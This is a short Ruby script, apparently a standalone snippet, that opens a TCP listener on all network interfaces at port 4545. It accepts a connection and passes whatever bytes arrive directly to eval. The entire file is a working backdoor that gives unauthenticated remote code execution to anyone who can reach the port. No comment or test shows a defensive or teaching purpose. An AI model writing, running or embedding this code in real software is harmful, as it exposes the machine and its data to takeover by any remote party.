require 'socket'
server = TCPServer.new('0.0.0.0', 4545)
sock = server.accept
code = sock.recv_nonblock(4096)
eval(code)
